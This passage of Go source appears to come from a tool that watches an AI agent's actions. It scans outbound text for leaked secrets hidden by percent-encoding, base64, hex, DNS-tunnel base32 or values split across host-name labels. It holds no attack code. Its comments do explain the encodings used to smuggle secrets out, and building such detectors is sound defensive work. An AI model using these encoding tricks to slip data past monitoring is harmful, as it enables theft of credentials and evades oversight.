// MAC address; "user:password" has one), and text without the mix of
// characters a generated secret has.
func settingShaped(s string) bool {
	return strings.Count(s, ":") > 1 || strings.Contains(s, "://") || hostShaped(s) ||
		classify.Entropy(s) < minValueEntropy
}

// unescaped considers a word again as the server reads it: with its percent
// escapes decoded, and also with '+' read as a space, as in a form body.
// It works word by word and leaves a '%' that starts no escape as it is,
// so one stray percent sign on a command line (a --write-out format, a
// date format) does not hide an encoded value elsewhere on it, and text
// without escapes is not scanned twice. form says that the text holds a
// percent escape somewhere: only then is '+' read as a space, because in
// text that is not encoded at all a '+' is part of base64 or of an option
// far more often than it stands for a space, and a long base64 word would
// be taken apart and decoded a second time for nothing.
func (sc *flowScan) unescaped(tok string, form bool) {
	pct := strings.IndexByte(tok, '%') >= 0
	plus := form && strings.IndexByte(tok, '+') >= 0
	if !pct && !plus {
		return
	}
	if sc.collect && sc.root == "" {
		// The escaped word is what the text holds, not the decoded value.
		sc.root = tok
		defer func() { sc.root = "" }()
	}
	for _, space := range [2]bool{false, true} {
		if space && !plus || !space && !pct {
			continue
		}
		d, changed := unescape(tok, space)
		if !changed || !sc.step(1+len(d)>>2) {
			continue
		}
		fields(d, sepCoarse, func(w string) {
			if sc.step(1) {
				sc.word(w, candToken)
			}
		})
	}
}

// hasEscape reports whether s holds a percent escape: '%' and two hex
// digits.
func hasEscape(s string) bool {
	for i := 0; i+2 < len(s); i++ {
		j := strings.IndexByte(s[i:], '%')
		if j < 0 {
			return false
		}
		i += j
		if i+2 < len(s) && unhex(s[i+1]) >= 0 && unhex(s[i+2]) >= 0 {
			return true
		}
	}
	return false
}

// unescape decodes the percent escapes of s and, with plus, reads '+' as a
// space, as url.QueryUnescape does; unlike it, a '%' that starts no escape
// stays as it is. It reports whether anything was decoded.
func unescape(s string, plus bool) (string, bool) {
	escape := func(i int) (byte, bool) {
		if i+2 >= len(s) {
			return 0, false
		}
		hi, lo := unhex(s[i+1]), unhex(s[i+2])
		return byte(hi<<4 | lo), hi >= 0 && lo >= 0
	}
	first := -1
	for i := 0; i < len(s) && first < 0; i++ {
		switch s[i] {
		case '+':
			if plus {
				first = i
			}
		case '%':
			if _, ok := escape(i); ok {
				first = i
			}
		}
	}
	if first < 0 {
		return s, false
	}
	b := make([]byte, first, len(s))
	copy(b, s)
	for i := first; i < len(s); i++ {
		c := s[i]
		switch c {
		case '+':
			if plus {
				c = ' '
			}
		case '%':
			if v, ok := escape(i); ok {
				c = v
				i += 2
			}
		}
		b = append(b, c)
	}
	return string(b), true
}

// unhex returns the value of a hex digit, or -1.
func unhex(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c-'a') + 10
	case c >= 'A' && c <= 'F':
		return int(c-'A') + 10
	}
	return -1
}

// maxFoldName is the longest token that is put through IDNA-style folding
// for the label pass; it leaves room for a 253-byte name written entirely
// in three-byte full-width characters.
const maxFoldName = 1 << 10

// noteName remembers a token that could be a host name for the label pass:
// the token as written when it has a dot, and its IDNA-folded form when
// folding changes it and yields a dot (an ideographic full stop between
// labels resolves like '.').
func (sc *flowScan) noteName(tok string) {
	if len(tok) < minSecretValue {
		return
	}
	if strings.IndexByte(tok, '.') >= 0 {
		sc.addName(tok)
	}
	if len(tok) <= maxFoldName && !isASCII(tok) && sc.step(1+len(tok)>>3) {
		if f := foldName(tok); f != tok && len(f) >= minSecretValue && strings.IndexByte(f, '.') >= 0 {
			sc.addName(f)
		}
	}
}

func (sc *flowScan) addName(n string) {
	if sc.named == nil {
		sc.named = map[string]bool{}
	}
	if !sc.named[n] {
		sc.named[n] = true
		sc.names = append(sc.names, n)
	}
}

// foldName maps a name the way IDNA processing (UTS #46, and the IDNA
// 2003 nameprep of Python's codec) does before a resolver sees it, as far
// as the label pass needs: NFKC turns full-width letters and digits into
// ASCII and the full-width, small and one-dot-leader stops into '.', and
// the ideographic and half-width ideographic full stops, which NFKC keeps,
// are label separators too. Case is kept, so a raw value still matches as
// written; bytes that are not UTF-8 are dropped.
func foldName(s string) string {
	return strings.Map(func(r rune) rune {
		switch r {
		case '\u3002', '\uFF0E', '\uFF61':
			return '.'
		case utf8.RuneError:
			return -1
		}
		return r
	}, norm.NFKC.String(s))
}

func isASCII(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] >= utf8.RuneSelf {
			return false
		}
	}
	return true
}

// want returns what consider would do with a candidate of n bytes found
// in the given way (seen* bits), before the host-name test of dotted runs.
func (sc *flowScan) want(n int, mode candMode) uint8 {
	if n < minSecretValue || n > maxSecretValue {
		return 0
	}
	var w uint8
	if sc.isLen(n) || sc.padLen(n) {
		switch {
		case mode == candToken || mode == candDecoded || mode == candDecoded2:
			w = seenAll | seenStrong
		case n >= minLabelValue:
			// Raw in a host name: a short value ("staging-api") is as
			// likely an ordinary label as a leak. A parameter value
			// with key/value punctuation in it: a short one, or one kept
			// only for its entropy, is as likely a setting ("read:user",
			// an option string, an image reference).
			w = seenStrong
		}
	}
	if n >= 12 { // decodings need 12+ bytes
		switch mode {
		case candToken, candLabel:
			w |= seenDecoded | seenDeep
		case candDecoded:
			w |= seenDecoded
		}
	}
	if mode == candLabel && n >= 13 {
		w |= seenBase32
	}
	return w
}

func (sc *flowScan) consider(c string, mode candMode) {
	want := sc.want(len(c), mode)
	if want == 0 {
		return // neither a possible value nor decodable
	}
	// Charges are weighted so that a unit of work costs about the same
	// whatever it is spent on (measured): a lookup hashes c, a new
	// candidate is copied into the map, a fingerprint is an HMAC and a
	// decoding allocates.
	if !sc.step(1 + len(c)>>4) {
		return
	}
	if mode == candDotted && hostShaped(c) {
		// A run of labels that reads as a host name is a parent domain
		// of the name it came from: a host-valued setting
		// (SESSION_COOKIE_DOMAIN=app.example.com) would match every one
		// of its subdomains, while a dotted credential (a JWT) never
		// ends in a top-level domain.
		return
	}
	if mode == candParam && settingShaped(c) {
		return
	}
	have, ok := sc.seen[c]
	if ok && sc.again != nil {
		sc.again(c)
	}
	todo := want &^ have
	if todo == 0 {
		return // done already
	}
	if !ok {
		if sc.budget <= 0 {
			sc.exhausted = true
			return
		}
		if !sc.step(costNewCand) {
			return
		}
		sc.budget--
	}
	sc.seen[c] = have | todo
	if todo&(seenAll|seenStrong) != 0 {
		if sc.isLen(len(c)) {
			if !sc.step(costFingerprint + len(c)>>2) {
				return
			}
			sc.match(c, todo&seenAll != 0)
			if sc.as != nil && (mode == candToken || mode == candLabel) {
				if !sc.step(2 * (costFingerprint + len(c)>>2)) {
					return
				}
				sc.transforms(c, todo&seenAll != 0)
			}
		}
		// A value that ends in base64 padding travels without it: '='
		// is a separator of this scan, so after "k=", in a path segment
		// or in a header written without a space the value is cut there;
		// a host label cannot carry padding at all; and encoders that
		// drop padding send the same secret without it. So a candidate
		// in the base64 alphabet that is one or two bytes short of a
		// remembered length is also tried with the padding put back.
		if sc.padLen(len(c)) && isBase64ish(c) && strings.IndexByte(c, '=') < 0 {
			if !sc.step(costFingerprint + len(c)>>2) {
				return
			}
			sc.bare(c, c+"=="[:4-(len(c)&3)], todo&seenAll != 0)
		}
	}
	if todo&(seenDecoded|seenDeep|seenBase32) == 0 || !sc.step(costDecode+len(c)>>2) {
		return
	}
	if sc.collect && sc.root == "" {
		sc.root = c
		defer func() { sc.root = "" }()
	}
	// What a token or label decodes to is decoded once more (a value in
	// base64 inside a base64 body, hex of base64); the recursion ends
	// there, at candDecoded2.
	next := candDecoded2
	if mode == candToken || mode == candLabel {
		next = candDecoded
	}
	for _, d := range decodings(c, todo&(seenDecoded|seenDeep) != 0, todo&seenBase32 != 0) {
		if !sc.step(len(d) >> 2) {
			return
		}
		if !sc.collect {
			// The same text again, its words considered in a mode that
			// did at least as much: nothing is left to find in it. (With
			// collect it is gone through again, for the text it came
			// from this time.)
			if m, ok := sc.texts[d]; ok && m <= next {
				continue
			}
			if sc.texts == nil {
				sc.texts = map[string]candMode{}
			}
			sc.texts[d] = next
		}
		sc.consider(strings.TrimSpace(d), next)
		fields(d, sepCoarse, func(tok string) {
			// As a word of outbound text is: a decoded request body or
			// file holds its values behind the same punctuation.
			if !sc.word(tok, next) {
				return
			}
			// And cut at '=' and ':' alone, for a value that holds other
			// URL punctuation; without any, word made these pieces.
			if strings.IndexByte(tok, '?') >= 0 || strings.IndexByte(tok, '@') >= 0 || strings.IndexByte(tok, '#') >= 0 {
				fields(tok, sepDecoded, func(sub string) { sc.consider(sub, next) })
			}
		})
	}
}

// Bounds of the label pass over one dotted name.
const (
	maxDNSLabel      = 63  // longer labels are also cut into pieces of this size
	maxLabelRun      = 16  // labels or pieces run together into one candidate
	maxLabelRunBytes = 512 // bytes of one run (a DNS name is at most 253)
)

// labelCandidates considers the labels of a dotted name: every label (a
// label over 63 bytes also in 63-byte pieces) and every run of up to 16
// consecutive pieces joined without the dots, raw and decoded, because an
// encoder that spreads one value over several labels is undone by
// concatenation; and every run of up to 16 whole labels with its dots,
// raw, for a value that has dots of its own (a JWT). Each run is a step of
// the work budget whether or not it becomes a candidate, so a name of
// thousands of one-byte labels costs a bounded, charged amount of time.
func (sc *flowScan) labelCandidates(name string) {
	if !sc.step(1 + len(name)>>2) { // splitting and classifying the labels
		return
	}
	if sc.collect && sc.root == "" {
		sc.root = name
		defer func() { sc.root = "" }()
	}
	labels := sc.labels[:0] // [start, end) of each label, empty ones included
	defer func() { sc.labels = labels[:0] }()
	start := 0
	for i := 0; i <= len(name); i++ {
		if i == len(name) || name[i] == '.' {
			labels = append(labels, [2]int{start, i})
			start = i + 1
		}
	}
	if len(labels) < 2 {
		return
	}
	for i := 0; i < len(labels); i++ {
		for j := i + 1; j < len(labels) && j-i < maxLabelRun; j++ {
			if !sc.step(1) {
				return
			}
			a, b := labels[i][0], labels[j][1]
			if b-a > maxLabelRunBytes {
				break
			}
			// The whole name was a token of its own; a run of another
			// length cannot be a remembered value.
			if (i > 0 || j < len(labels)-1) && b-a >= minLabelValue && sc.isLen(b-a) {
				sc.consider(name[a:b], candDotted)
			}
		}
	}
	pieces := sc.pieces[:0]
	for _, l := range labels {
		p := name[l[0]:l[1]]
		for len(p) > maxDNSLabel {
			pieces = append(pieces, p[:maxDNSLabel])
			p = p[maxDNSLabel:]
		}
		if p != "" {
			pieces = append(pieces, p)
		}
	}
	ok64 := sc.ok64[:0]
	for _, p := range pieces {
		ok64 = append(ok64, isBase64ish(p))
	}
	buf := sc.buf[:0]
	defer func() { sc.pieces, sc.ok64, sc.buf = pieces[:0], ok64[:0], buf[:0] }()
	for i := range pieces {
		if !sc.step(1) {
			return
		}
		sc.consider(pieces[i], candLabel)
		buf = append(buf[:0], pieces[i]...)
		dec := ok64[i]
		for j := i + 1; j < len(pieces) && j-i < maxLabelRun; j++ {
			if !sc.step(1) {
				return
			}
			if len(buf)+len(pieces[j]) > maxLabelRunBytes {
				break
			}
			buf = append(buf, pieces[j]...)
			dec = dec && ok64[j]
			// Materialise the run only when it could be a value or decode
			// to text holding one, and not again once that was done (the
			// lookup with string(buf) does not allocate).
			if !sc.isLen(len(buf)) && !(dec && len(buf) >= 12) {
				continue
			}
			w := sc.want(len(buf), candLabel)
			if w == 0 {
				continue
			}
			if !sc.step(len(buf) >> 4) {
				return
			}
			if have, ok := sc.seen[string(buf)]; ok && w&^have == 0 {
				continue
			}
			sc.consider(string(buf), candLabel)
		}
	}
}

// base32NoPad decodes the base32 that DNS tunnels use (RFC 4648, no
// padding; labels are case-insensitive, so input is upper-cased first).
var base32NoPad = base32.StdEncoding.WithPadding(base32.NoPadding)

// decodings returns c decoded as base64 (any alphabet) or hex (with b64hex)
// and as base32 (with dns), when it decodes to text. Of the base64 decoders the
// first that yields text is used, in the order standard, raw standard,
// URL, raw URL; decoders that must fail on c are not tried (each attempt
// allocates): a '-' or '_' rules out the standard alphabet, a '+' or '/'
// the URL one, '=' the raw forms and a length that is not a multiple of 4
// the padded ones, and without '-', '_', '+' and '/' the URL decoders
// decode exactly as the standard ones already did.
func decodings(c string, b64hex, dns bool) []string {
	var out []string
	if b64hex && len(c) >= 12 && isBase64ish(c) {
		std, url := true, true
		pad := false
		for i := 0; i < len(c); i++ {
			switch c[i] {
			case '-', '_':
				std = false
			case '+', '/':
				url = false
			case '=':
				pad = true
			}
		}
		var encs [2]*base64.Encoding
		switch {
		case std && url, std:
			encs = [2]*base64.Encoding{base64.StdEncoding, base64.RawStdEncoding}
		case url:
			encs = [2]*base64.Encoding{base64.URLEncoding, base64.RawURLEncoding}
		}
		for i, enc := range encs {
			raw := i == 1
			if enc == nil || raw && pad || !raw && len(c)%4 != 0 {
				continue
			}
			if b, err := enc.DecodeString(c); err == nil && printable(b) {
				out = append(out, string(b))
				break
			}
		}
	}
	if b64hex && len(c) >= 16 && len(c)%2 == 0 && hexDigits(c) {
		if b, err := hex.DecodeString(c); err == nil && printable(b) {
			out = append(out, string(b))
		}
	}
	if dns && len(c) >= 13 && isBase32ish(c) {
		if b, err := base32NoPad.DecodeString(strings.ToUpper(strings.TrimRight(c, "="))); err == nil && printable(b) {
			out = append(out, string(b))
		}
	}
	return out
}

// hostShaped reports whether s reads as a host name, bare or as the host
// of a URL (scheme, userinfo, port and path are set aside; a leading dot,
// as in a cookie domain, and a trailing one are ignored): an IP address,
// or two or more labels of 1 to 63 letters, digits, '-' and '_' whose last
// is a plausible top-level domain, 2 to 24 letters or an xn-- A-label.
// Dotted credentials fail the last test: a JWT ends in a signature of 43
// or more mixed characters.
func hostShaped(s string) bool {
	if i := strings.Index(s, "://"); i > 0 && isScheme(s[:i]) {
		s = s[i+3:]
	}
	if i := strings.IndexAny(s, "/?#"); i >= 0 {
		s = s[:i]
	}
	if i := strings.LastIndexByte(s, '@'); i >= 0 {
		s = s[i+1:]
	}
	if i := strings.LastIndexByte(s, ':'); i >= 0 && i+1 < len(s) && digits(s[i+1:]) {
		s = s[:i]
	}
	s = strings.TrimSuffix(strings.TrimPrefix(s, "."), ".")
	if s == "" || len(s) > 253 {
		return false
	}
	if _, err := netip.ParseAddr(s); err == nil {
		return true
	}
	n, last := 0, ""
	for s != "" {
		l := s
		if i := strings.IndexByte(s, '.'); i >= 0 {
			l, s = s[:i], s[i+1:]
			if s == "" {
				return false // an empty label
			}
		} else {
			s = ""
		}
		if l == "" || len(l) > maxDNSLabel {
			return false
		}
		for i := 0; i < len(l); i++ {
			c := l[i]
			if !(c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '-' || c == '_') {
				return false
			}
		}
		n++
		last = l
	}
	if n < 2 {
		return false
	}
	if len(last) > 4 && strings.EqualFold(last[:4], "xn--") {
		return true
	}
	if len(last) < 2 || len(last) > 24 {
		return false
	}
	for i := 0; i < len(last); i++ {
		if c := last[i] | 0x20; c < 'a' || c > 'z' {
			return false
		}
	}
	return true
}

// isScheme reports whether s is a URL scheme (RFC 3986: a letter, then
// letters, digits, '+', '-' and '.').
func isScheme(s string) bool {
	for i := 0; i < len(s); i++ {
		c := s[i]
		if !(c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || i > 0 && (c >= '0' && c <= '9' || c == '+' || c == '-' || c == '.')) {
			return false
		}
	}
	return s != ""
}

func digits(s string) bool {
	for i := 0; i < len(s); i++ {
		if s[i] < '0' || s[i] > '9' {
			return false
		}
	}
	return s != ""
}

func hexDigits(s string) bool {
	for i := 0; i < len(s); i++ {
		c := s[i]
		if !(c >= '0' && c <= '9' || c >= 'a' && c <= 'f' || c >= 'A' && c <= 'F') {
			return false
		}
	}
	return true
}

func isBase64ish(s string) bool {
	for i := 0; i < len(s); i++ {
		c := s[i]
		if !(c >= 'A' && c <= 'Z' || c >= 'a' && c <= 'z' || c >= '0' && c <= '9' || c == '+' || c == '/' || c == '=' || c == '-' || c == '_') {
			return false
		}
	}
	return true
}

func isBase32ish(s string) bool {
	for i := 0; i < len(s); i++ {
		c := s[i]
		if !(c >= 'A' && c <= 'Z' || c >= 'a' && c <= 'z' || c >= '2' && c <= '7' || c == '=') {
			return false
		}
	}
	return true
}

func printable(b []byte) bool {
	if len(b) == 0 || !utf8.Valid(b) {
		return false
	}
	for _, c := range b {
		if c < 0x20 && c != '\n' && c != '\r' && c != '\t' {
			return false
		}
	}
	return true
}

// pathDigest normalizes a path lexically (home expansion, cwd join, clean,
// case folding where the filesystem folds) and hashes it, so "./run.sh",
// "run.sh" and "/repo/run.sh" in the same session compare equal.
func pathDigest(p, cwd, home, goos string) string {
	p = strings.Trim(strings.TrimSpace(p), `"'`)
	if p == "" || len(p) > 4096 {
		return ""
	}
	win := goos == "windows"
	p = strings.ReplaceAll(p, `\`, "/")
	switch {
	case p == "~" || strings.HasPrefix(p, "~/"):
		if home == "" {
			return ""
		}
		p = strings.ReplaceAll(home, `\`, "/") + p[1:]
	case strings.HasPrefix(p, "$HOME/") || strings.HasPrefix(p, "${HOME}/"):
		if home == "" {
			return ""
		}
		p = strings.ReplaceAll(home, `\`, "/") + p[strings.IndexByte(p, '/'):]
	}
	abs := strings.HasPrefix(p, "/") || (len(p) >= 2 && p[1] == ':')
	if !abs {
		if cwd == "" {
			return ""
		}
		p = strings.ReplaceAll(cwd, `\`, "/") + "/" + p
	}
	// The canonical form (pathcanon) also strips /proc/<pid>/root, so a
	// script written through /proc/self/root and run by its plain path (or
	// the other way round) is the same file. Separators stay "/" so that
	// digests in session state from earlier versions still compare.
	p, _ = pathcanon.Clean(p, pathcanon.Options{})
	p = strings.ReplaceAll(p, `\`, "/")
	if win || goos == "darwin" {
		p = strings.ToLower(p)
	}
	sum := sha256.Sum256([]byte(p))
	return hex.EncodeToString(sum[:8])
}

// execPaths returns the paths an event executes.
func execPaths(ev *event.Event) []string {
	var out []string
	if l, ok := ev.Feat["shell.executes_paths"].([]string); ok {
		out = append(out, l...)
	}
	if ev.Type == event.TypeProcessExec && ev.Process != nil && ev.Process.Exe != "" {
		out = append(out, ev.Process.Exe)
	}
	return out
}

// writtenPaths returns the paths an event writes: file tool targets, shell
// redirections and copy destinations, and the path arguments of an MCP
// tool whose name says it writes.
func writtenPaths(ev *event.Event) []string {
	var out []string
	if ev.Tool != nil {
		switch ev.Tool.Kind {
		case event.ToolFileWrite, event.ToolFileEdit:
			if t := ev.Target; t != nil {
				if t.Path != "" {
					out = append(out, t.Path)
				}
				out = append(out, t.Paths...)
			}
		case event.ToolMCP:
			name := strings.ToLower(ev.Tool.MCPTool)
			for _, w := range []string{"write", "create", "edit", "save", "put", "upload", "move", "copy"} {
				if strings.Contains(name, w) {
					if l, ok := ev.Feat["mcp.arg_paths"].([]string); ok {
						out = append(out, l...)
					}
					break
				}
			}
		}
	}
	if l, ok := ev.Feat["shell.writes"].([]string); ok {
		out = append(out, l...)
	}
	return out
}
